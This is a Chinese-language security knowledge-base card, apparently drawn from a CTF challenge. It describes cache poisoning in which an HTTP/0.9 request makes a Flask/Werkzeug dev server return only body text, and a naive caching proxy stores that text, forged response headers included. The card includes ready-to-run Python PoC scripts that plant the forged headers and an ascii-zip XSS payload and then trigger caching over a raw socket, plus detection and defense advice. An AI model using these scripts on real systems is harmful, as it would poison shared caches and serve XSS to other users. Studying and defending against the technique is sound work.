---
id: web-generic-cache-poisoning-http09-body-only-fake-response-headers
title: HTTP/0.9 让 Flask 内置服务器只回响应体：可控正文首行伪造 HTTP/1.0 200 OK 响应头，前端缓存照单全收形成缓存投毒/响应头注入
type: scenario
domain: web
path: web/generic/cache-poisoning
technique: http09-body-only-fake-response-header-cache-poisoning
tags:
- web
- cache-poisoning
- http-0-9
- response-splitting
- header-injection
- flask
- werkzeug
- reverse-proxy
- xss
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1334
  verified_at: '2026-12-16T21:51:07+08:00'
  notes: 已对照原文全文与图片核对：代理条件（GET && 响应前缀 HTTP/1.0 200 OK 的 15 字节 strncmp && 总长<=1048575 才 set_cache）、Flask 内置服务器 HTTP/0.9 只回响应体、伪造头块与 PoC 串均与原文/截图一致；原文无受影响版本与 CVE，未设 affected_versions。
url: /docs/web/generic/cache-poisoning/web-generic-cache-poisoning-http09-body-only-fake-response-headers/
draft: false
kb_aliases:
- HTTP/0.9 缓存投毒
- HTTP/0.9 响应体伪造响应头
- Flask 内置服务器 HTTP/0.9
- 缓存代理响应头注入
- HTTP/0.9 无响应头
- 缓存投毒伪造 Content-Type
---

## 一句话结论

前端缓存代理只用字符串判断“请求是 GET 且后端原始响应以 `HTTP/1.0 200 OK` 开头”就整段缓存，而后端 Flask 内置开发服务器（Werkzeug）对 HTTP/0.9 请求只返回响应体、不带状态行/响应头；攻击者把可控正文写成以 `HTTP/1.0 200 OK\r\n` 开头的“伪造响应头 + 体”，用 `GET <path> HTTP/0.9` 让代理把这个正文当成完整响应缓存下来，随后普通 HTTP/1.1 用户（管理员浏览器）命中缓存拿到攻击者伪造的响应头（`Content-Encoding`、`Content-Type` 等），形成缓存投毒/响应头注入。

## 原理

- **前端缓存代理逻辑**（原文逆向其二进制）：每连接开线程处理；`sscanf(buf, "%s %s %s", ...)` 解析请求行得到 method、URI、version，逐行按 `:` 拆请求头。
  - 取缓存前判断：仅当 method 为 `GET` 且 `check_if_cached(<URI path>)` 命中，才 `write_to_client` 直接回缓存内容。
  - 未命中则修改部分请求头后转发给后端，把响应逐块回传给客户端并累计进 `r_buffer`（总长 ≤ 1048575 字节）。
  - **缓存条件**：method == `GET` 且响应缓冲区开头与 `"HTTP/1.0 200 OK"`（`strncmp` 15 字节）相等，就 `set_cached(path, response_buffer, len)` 整段存下。
  - 关键：它信任“后端响应文本”的字节开头来判定可缓存，并且缓存的是整段原始响应缓冲区。
- **Flask 内置服务器支持 HTTP/0.9**：题目提示里的 `WARNING: Do not use the development server in a production environment` 就是线索。Werkzeug 开发服务器对 `GET / HTTP/0.9` 只回 ASCII 正文（无状态行、无响应头）；而 Nginx / Apache 对 HTTP/0.9 请求直接回 `400 Bad Request`。HTTP/0.9 的响应本无“响应头”概念。
- **投毒过程**：攻击者先创建一条正文可控的条目（quote），正文开头就是伪造响应头块（`HTTP/1.0 200 OK` + 额外头 `Content-Encoding: deflate`、`Content-Type: text/html;` 等）；再向缓存代理发 `GET /api/quote/<id> HTTP/0.9`。代理按原版本把请求转发给后端 → Flask 只回正文 → 正文以 `HTTP/1.0 200 OK` 开头 → 代理判定可缓存并原样存入缓存。之后任何 HTTP/1.1 客户端请求同一 path 命中缓存，收到的是攻击者伪造的整个“响应”（伪造响应头 + 伪造 body）。
- **为什么成立**：缓存层按 HTTP/1.1 假设解析后端响应（应有状态行与头），后端却按 HTTP/0.9 语义只给正文；HTTP 版本语义不一致导致攻击者正文被当成响应头。
- 单纯 HTTP/0.9 响应不会以 `HTTP/1.0 200 OK` 开头，本来不会被缓存；绕过点就是正文可由攻击者控制并把这一行放在最前面。

## 触发条件

- 前置有缓存层/反向代理，仅凭后端响应开头字符串判断是否缓存，且缓存整段响应文本；
- 后端是 Flask 内置开发服务器（Werkzeug）等支持 HTTP/0.9 的服务器，对 HTTP/0.9 只返回响应体；
- 页面存在攻击者可控的响应体片段，且能出现在响应体最前面（正文先被 HTML 实体转义也不影响，见关联卡）；
- 代理把 HTTP/0.9 请求按原版本转发给后端，而不是先规范化/拒绝。

## 利用步骤

1. 创建正文可控的条目，正文 = 伪造响应头块 + 载荷：`HTTP/1.0 200 OK\r\nHTTP/1.0 302 OK\r\nContent-Encoding: deflate\r\nContent-Type: text/html;\r\nContent-Lexngth: {len}\r\n\r\n` + 压缩载荷（见关联卡）；从提交后 302 的 `Location`（形如 `.../quote#<uuid>`）取出条目 uuid。
2. 用原始 socket 给缓存代理发 `GET /api/quote/<uuid> HTTP/0.9`（原文附带了 Connection/Host/Range 等一批常见浏览器头，可照抄）。
3. 代理转发到后端；后端按 HTTP/0.9 只回正文（即伪造响应头 + 载荷，开头 `HTTP/1.0 200 OK`）；代理按“GET + 以 HTTP/1.0 200 OK 开头”条件把整段缓存。
4. 让管理员/受害者用浏览器访问同一 path：命中缓存，浏览器收到伪造响应头，按 `Content-Encoding: deflate` 解压 `text/html` 正文 → XSS。
5. 验证：`curl -v http://<host>:<port>/api/quote/<uuid>` 可看到响应头里出现伪造的 `Content-Encoding: deflate`、`Content-Type: text/html;` 及压缩正文。

## PoC

```python
import requests

headers = {
    'Origin': 'http://<target>',
    'Content-Type': 'application/x-www-form-urlencoded; charset=utf-8',
}

# ascii-zip 压缩后的载荷：只含 [A-Za-z0-9]，可穿过 HTML 实体编码
wow = 'D0Up0IZUnnnnnnnnnnnnnnnnnnnUU5nnnnnn3SUUnUUUwCiudIbEAtwwwEtswGpDttpDDwt3ww03sG333333swwG03333sDDdFPiOMwSgoZOwMYzcoogqffVAaFVvaFvQFVaAfgkuSmVvNnFsOzyifOMwSgoy4'

data = {
    'quote': 'HTTP/1.0 200 OK\r\nHTTP/1.0 302 OK\r\nContent-Encoding: deflate\r\nContent-Type: text/html;\r\nContent-Lexngth: {length}\r\n\r\n'.format(length=len(wow)) + wow,
    'attribution': ''
}
r = requests.post('http://<target>/quotes/new', headers=headers, data=data)
key = r.history[0].headers['Location'].split('quote#')[1]   # 条目 uuid
```

```python
# 用 HTTP/0.9 请求触发缓存投毒（原文 pwn.remote 版本）
from pwn import *
r = remote('<target_host>', <port>)
r.sendline('''GET /api/quote/{target} HTTP/0.9
Connection: keep-alive
Host: <target_host>:<port>
Range: bytes=0-2
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:10.0.3) Gecko/20120305 Firefox/10.0.3
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Charset: iso-8859-15
Accept-Language: ko-KR,ko;q=0.9,en-US;q=0.8,en;q=0.7
Proxy-Connection: close

'''.replace('\n', '\r\n').format(target=key))
r.close()
```

投毒后 HTTP/1.1 的 `curl -v` 可看到伪造头：

```
< HTTP/1.0 200 OK
< HTTP/1.0 302 OK
< Content-Encoding: deflate
< Content-Type: text/html;
< Content-Lexngth: 158
<
<D0Up0IZUnnnnnnnnnnnnnnnnnnnUU5nnnnnn3SUUnUUUwCiudIbEAtwwwEtswGpDttpDDwt3ww03sG333333swwG03333sDDdFPiOMwSgoZOwMYzcoogqffVAaFVvaFvQFVaAfgkuSmVvNnFsOzyifOMwSgoy4
```

## 变体与关联

- 载荷解码部分：[[web-generic-xss-content-encoding-deflate-ascii-zip-html-entity-bypass]]。
- 泛化：只要能控制响应体前缀，就可把伪造头换成任意响应头（`Set-Cookie`、`Location`、`Content-Security-Policy`、`Content-Disposition` 等），不只是 XSS。
- 关联：同类“缓存与后端解析/语义不一致”思路见 [[web-generic-cache-poisoning-unkeyed-query-parameter-cloaking]]、[[web-generic-cache-poisoning-origin-crlf-ie-edge-utf7-xss]]；HTTP 版本差异另见 [[web-generic-auth-http10-downgrade-403-bypass-origin-ip]]（HTTP/1.0 降级绕规则）与 [[web-generic-http-smuggling-jetty-http09-double-cl-chunk-size-truncation]]（HTTP/0.9 走私），均非同链。

## 检测与防御

- 检测：缓存代理/Web 日志中出现 `HTTP/0.9` 请求行（尤其带后续头的原始 HTTP/0.9 请求）；缓存响应中出现重复状态行（如正文伪造的 `HTTP/1.0 302 OK`）或异常 `Content-Encoding`/`Content-Type`；GET 请求响应体开头出现 `HTTP/` 文本。
- 防御：入口直接拒绝 HTTP/0.9 请求（返回 400）；用可信的响应解析器判定缓存资格，不要用“响应文本前缀字符串”判定；缓存仅接受源站框架生成的结构化响应；统一 HTTP 版本规范化；用生产级 WSGI 服务器替换 Werkzeug 开发服务器，并使用严格响应头解析；配合 CSP。
